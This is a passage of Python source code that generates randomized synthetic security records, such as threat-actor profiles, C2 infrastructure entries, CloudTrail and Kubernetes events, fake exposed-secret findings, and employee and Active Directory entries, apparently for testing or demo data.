            "sophistication": random.choice(["Advanced","Expert","Intermediate","Minimal","Innovator"]),
            "active_since": str(random.randint(2005, 2022)),
            "last_observed": rand_ts(fmt="%Y-%m-%d"),
            "targeted_sectors": random.sample(["Defense","Financial","Government","Healthcare","Energy","Critical Infrastructure","Aerospace","Technology","Telecommunications"], random.randint(2, 5)),
            "targeted_countries": random.sample(COUNTRIES, random.randint(2, 6)),
            "primary_tools": random.sample(MALWARE_FAMILIES, random.randint(2, 6)),
            "mitre_groups": [f"G{random.randint(100,200):04d}"],
            "attack_techniques": [f"T{random.randint(1000,1999)}" for _ in range(random.randint(3, 10))],
            "c2_infra": [rand_domain() for _ in range(random.randint(2, 8))],
            "known_vulnerabilities": [rand_cve() for _ in range(random.randint(1, 5))],
            "description": f"Advanced threat actor believed to operate on behalf of {random.choice(COUNTRIES)} government.",
        }

    @staticmethod
    def osint_persona() -> dict:
        name = rand_name()
        return {
            "persona_id": f"PSN-{random.randint(10000,99999)}",
            "real_name": name,
            "alias": rand_username(name),
            "online_handles": [rand_username() for _ in range(random.randint(1, 5))],
            "email_addresses": [rand_email(name), rand_email()],
            "phone_numbers": [f"+{random.randint(1,99)}{random.randint(1000000000,9999999999)}" for _ in range(random.randint(1, 3))],
            "ip_addresses": [rand_ip() for _ in range(random.randint(1, 4))],
            "social_media": {
                "linkedin": f"linkedin.com/in/{rand_username(name)}",
                "twitter": f"@{rand_username(name)}",
                "github": f"github.com/{rand_username(name)}",
                "telegram": f"@{rand_username(name)}",
            },
            "location": f"{random.choice(CITIES)}, {random.choice(STATES)}",
            "country": random.choice(COUNTRIES),
            "employer": random.choice(ORG_NAMES),
            "role": random.choice(["Security Researcher","Red Team Operator","Threat Intelligence Analyst","Malware Developer","Broker","Recruiter"]),
            "languages": random.sample(["English","Russian","Chinese","Farsi","Korean","Arabic","Spanish"], random.randint(1, 3)),
            "pgp_fingerprint": " ".join(f"{random.randint(0,65535):04X}" for _ in range(10)),
            "bitcoin_address": f"1{''.join(random.choices(string.ascii_letters+string.digits, k=33))}",
            "dark_web_forums": [f"{''.join(random.choices(string.ascii_lowercase,k=12))}.onion/user/{rand_username()}" for _ in range(random.randint(0, 3))],
            "known_associates": [rand_name() for _ in range(random.randint(1, 5))],
        }

    @staticmethod
    def c2_infrastructure() -> dict:
        return {
            "infra_id": f"C2-{random.randint(10000,99999)}",
            "ip_address": rand_ip(),
            "domain": rand_domain(),
            "port": random.choice([80, 443, 4444, 8080, 8443, 53, 8888, 1337, 31337, 6667, 6697]),
            "protocol": random.choice(["HTTPS","HTTP","DNS","TCP","SMB","ICMP","SMTP"]),
            "c2_framework": random.choice(["Cobalt Strike","Metasploit","Empire","Havoc","Brute Ratel","Sliver","Nighthawk","PoshC2","Merlin"]),
            "beacon_profile": random.choice(["default","malleable","custom-cdn","jquery","gmail"]),
            "jarm_fingerprint": rand_hash("md5"),
            "ssl_cert_subject": f"CN={rand_domain()}, O={random.choice(ORG_NAMES)}, C={random.choice(['US','RU','CN','IR','KP'])}",
            "registrar": random.choice(["GoDaddy","Namecheap","reg.ru","HiChina","OnlineNIC"]),
            "hosting_provider": random.choice(["AWS","DigitalOcean","Vultr","OVH","Hetzner","Frantech","Cloudflare","Bulletproof-VPS"]),
            "hosting_country": random.choice(COUNTRIES),
            "first_seen": rand_ts(fmt="%Y-%m-%d"),
            "last_active": rand_ts(fmt="%Y-%m-%d"),
            "threat_actor": random.choice(THREAT_ACTORS),
            "malware_family": random.choice(MALWARE_FAMILIES),
            "tor_exit_node": random.choice([True, False, False]),
            "vpn_detected": random.choice([True, True, False]),
            "asn": random.randint(100, 65000),
            "passive_dns_count": random.randint(1, 50),
            "tags": random.sample(["c2","beacon","stage2","redirector","teamserver"], random.randint(1, 3)),
        }

    # ══════ CLOUD / INFRA ════════════════════════════════════════════════════

    @staticmethod
    def aws_cloudtrail() -> dict:
        svc     = random.choice(AWS_SERVICES)
        actions = {
            "EC2":    ["DescribeInstances","RunInstances","TerminateInstances","StartInstances","StopInstances"],
            "S3":     ["GetObject","PutObject","DeleteObject","ListBucket","CreateBucket","DeleteBucket","PutBucketPolicy"],
            "IAM":    ["CreateUser","DeleteUser","AttachUserPolicy","CreateAccessKey","UpdateAssumeRolePolicy","PutRolePolicy","CreateRole"],
            "Lambda": ["InvokeFunction","CreateFunction","UpdateFunctionCode","GetFunction","AddPermission"],
            "CloudTrail": ["StopLogging","DeleteTrail","PutEventSelectors","CreateTrail","UpdateTrail"],
        }
        api_action = random.choice(actions.get(svc, ["DescribeResource","ListResources","GetResource","PutResource"]))
        user = rand_username()
        return {
            "eventTime": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "eventVersion": "1.08",
            "eventSource": f"{svc.lower()}.amazonaws.com",
            "eventName": api_action,
            "awsRegion": random.choice(AWS_REGIONS),
            "sourceIPAddress": rand_ip(),
            "userAgent": random.choice(["aws-cli/2.13","boto3/1.34","Terraform/1.5","console.amazonaws.com","aws-sdk-go/1.50","Python/3.11"]),
            "userIdentity": {
                "type": random.choice(["IAMUser","AssumedRole","Root","AWSService"]),
                "principalId": f"AIDA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
                "arn": f"arn:aws:iam::{random.randint(100000000000,999999999999)}:{'user' if random.random()>.4 else 'role'}/{user}",
                "accountId": str(random.randint(100000000000,999999999999)),
                "userName": user,
            },
            "requestParameters": {"region": random.choice(AWS_REGIONS)},
            "responseElements": None,
            "requestID": rand_guid(),
            "eventID": rand_guid(),
            "readOnly": random.choice([True, False]),
            "errorCode": random.choice(["","","","AccessDenied","UnauthorizedOperation","NoSuchBucket"]),
            "errorMessage": "",
        }

    @staticmethod
    def kubernetes_event() -> dict:
        ns   = random.choice(K8S_NAMESPACES)
        evt  = random.choice(K8S_EVENTS)
        kind = random.choice(["Pod","Deployment","Service","ConfigMap","Secret","Node","DaemonSet","StatefulSet","Job","CronJob"])
        name = f"{random.choice(['web','api','db','cache','worker','monitor'])}-{random.choice(['prod','staging','v2','main'])}-{rand_hash('md5')[:5]}"
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "cluster": f"k8s-{random.choice(['prod','staging','dev','sec'])}-{random.randint(1,5):02d}",
            "namespace": ns, "kind": kind, "name": name, "reason": evt,
            "message": f"{evt} {kind}/{name} in namespace {ns}",
            "count": random.randint(1, 500),
            "source_component": random.choice(["kubelet","kube-scheduler","kube-controller-manager","cluster-autoscaler"]),
            "source_host": f"node-{random.randint(1,20):02d}",
            "type": random.choice(["Normal","Warning","Warning","Normal"]),
            "uid": rand_guid(),
            "resource_version": str(random.randint(100000, 9999999)),
            "labels": {
                "app": name.split("-")[0],
                "env": random.choice(["prod","staging","dev"]),
                "version": f"v{random.randint(1,10)}.{random.randint(0,9)}.{random.randint(0,9)}",
            },
            "container_image": f"{random.choice(['nginx','alpine','python','node','golang','redis','postgres'])}:{random.randint(3,22)}.{random.randint(0,9)}",
            "exit_code": random.choice([0, 0, 0, 1, 137, 143]),
        }

    @staticmethod
    def exposed_secret() -> dict:
        stype    = random.choice(SECRET_TYPES)
        prefixes = {
            "AWS_ACCESS_KEY": "AKIA", "GITHUB_TOKEN": "ghp_",
            "SLACK_WEBHOOK": "https://hooks.slack.com/services/T",
            "STRIPE_SECRET": "sk_live_",
        }
        prefix = prefixes.get(stype, "")
        value  = prefix + "".join(random.choices(string.ascii_letters + string.digits, k=40))
        return {
            "secret_id": f"SEC-{random.randint(10000,99999)}",
            "secret_type": stype, "secret_value": value,
            "entropy": round(random.uniform(3.5, 6.0), 2),
            "file_path": random.choice([".env","config/settings.py","src/main.js","Dockerfile","docker-compose.yml","terraform.tfvars",".github/workflows/deploy.yml"]),
            "repo": f"{rand_username()}/{random.choice(['app','backend','deploy','infra','config','microservice'])}",
            "commit_sha": rand_hash("sha1")[:40],
            "author": rand_name(),
            "author_email": rand_email(),
            "committed_at": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "first_exposed": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "is_valid": random.choice([True, True, False]),
            "risk_level": random.choice(SEVERITY_LEVELS[:4]),
            "scanner": random.choice(["Gitleaks","TruffleHog","detect-secrets","custom","GitHub Secret Scanning"]),
            "remediation": random.choice(["Revoke and rotate","Delete from history","Mark as false positive","Under review"]),
        }

    # ══════ CORPORATE / IDENTITY ═════════════════════════════════════════════

    @staticmethod
    def employee_record() -> dict:
        name   = rand_name()
        domain = random.choice(DOMAINS)
        return {
            "employee_id": f"EMP-{random.randint(10000,99999)}",
            "full_name": name,
            "first_name": name.split()[0],
            "last_name": name.split()[1],
            "email": rand_email(name, domain),
            "username": rand_username(name),
            "title": random.choice(["Software Engineer","Senior Analyst","Security Engineer","DevSecOps Engineer","Systems Administrator","Network Engineer","Cyber Threat Analyst","ISSO","Project Manager","Director of IT","CISO","VP Engineering"]),
            "department": random.choice(["Engineering","Cybersecurity","Operations","IT","Legal","HR","Finance","Executive","Compliance","Business Development"]),
            "manager": rand_name(),
            "phone": f"+1 ({random.randint(200,999)}) {random.randint(200,999)}-{random.randint(1000,9999)}",
            "office": f"{random.choice(CITIES)}, {random.choice(STATES)}",
            "hire_date": rand_ts(fmt="%Y-%m-%d"),
            "clearance": random.choice(CLEARANCE_LEVELS),
            "account_enabled": random.choice([True, True, True, False]),
            "last_login": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "failed_logins_30d": random.randint(0, 20),
            "privileged": random.choice([True, False, False, False]),
            "vpn_access": random.choice([True, False]),
            "mfa_enrolled": random.choice([True, True, False]),
            "workstation": rand_hostname("windows"),
        }

    @staticmethod
    def federal_contract() -> dict:
        return {
            "contract_number": f"W{random.randint(100,999)}-{random.randint(10,99)}-{random.choice(['D','C','P','R'])}-{random.randint(1000,9999)}",
            "piid": f"SPRRA{random.randint(1,2)}-{random.randint(10,25)}-{''.join(random.choices(string.ascii_uppercase+string.digits,k=8))}",
            "agency": random.choice(["Department of Defense","DHS","GSA","IRS","USCYBERCOM","DISA","NSA","CIA","FBI","DoJ","DARPA","AFRL","ONR"]),
            "contracting_office": random.choice(["DISA DITCO","ARMY ACC","NAVY SPAWAR","USAF AFLCMC","GSA FAS","DHS CISA Acquisition"]),
            "vendor": random.choice(ORG_NAMES),
            "vendor_cage": "".join(random.choices(string.ascii_uppercase + string.digits, k=5)),
            "award_date": rand_ts(fmt="%Y-%m-%d"),
            "period_of_performance_start": rand_ts(fmt="%Y-%m-%d"),
            "period_of_performance_end": rand_ts(fmt="%Y-%m-%d"),
            "base_value": random.randint(50000, 50_000_000),
            "total_value_with_options": random.randint(100000, 250_000_000),
            "contract_type": random.choice(["FFP","T&M","CPFF","IDIQ","BPA","GWAC","MAC","SBIR"]),
            "naics_code": random.choice([541511, 541512, 541513, 541519, 541690, 611420, 517311]),
            "psc": random.choice(["D301","D302","D307","R408","R425","IT01","IT02","IT06"]),
            "place_of_performance": f"{random.choice(CITIES)}, {random.choice(STATES)}",
            "set_aside": random.choice(["SDVOSB","8(a)","HUBZone","WOSB","Full and Open","SB"]),
            "classification": random.choice(["Unclassified","CUI","Secret","Top Secret"]),
        }

    @staticmethod
    def ad_entry() -> dict:
        name   = rand_name()
        domain = random.choice([d.split(".")[0].upper() for d in DOMAINS])
        return {
            "distinguishedName": f"CN={name},OU={random.choice(['Users','Service Accounts','Privileged Users','Contractors'])},DC={domain},DC=LOCAL",
            "sAMAccountName": rand_username(name),
            "userPrincipalName": rand_email(name),
            "displayName": name,
            "givenName": name.split()[0],
            "sn": name.split()[1],
            "objectGUID": rand_guid(),
            "objectSid": rand_sid(),
            "memberOf": [f"CN={random.choice(['Domain Users','Domain Admins','Enterprise Admins','Remote Desktop Users','VPN Users','Security Operators'])},CN=Users,DC={domain},DC=LOCAL" for _ in range(random.randint(1, 5))],
            "primaryGroupID": random.choice([512, 513, 514, 515, 518, 519]),
            "userAccountControl": random.choice([512, 514, 66048, 66050, 8192, 4096]),
            "pwdLastSet": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "lastLogon": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "badPwdCount": random.randint(0, 10),
            "logonCount": random.randint(0, 5000),
            "accountExpires": random.choice(["Never","2025-06-30T00:00:00Z","2024-12-31T00:00:00Z"]),
            "adminCount": random.choice([0, 0, 0, 1]),
            "servicePrincipalName": [f"{random.choice(['HTTP','MSSQLSvc','cifs'])}/{rand_hostname()}.{domain}.LOCAL:{rand_port('well_known')}" for _ in range(random.randint(0, 2))],
            "description": random.choice(["","Service account for web application","Admin account - handle with care","Contractor access - expires EOY",""]),
        }
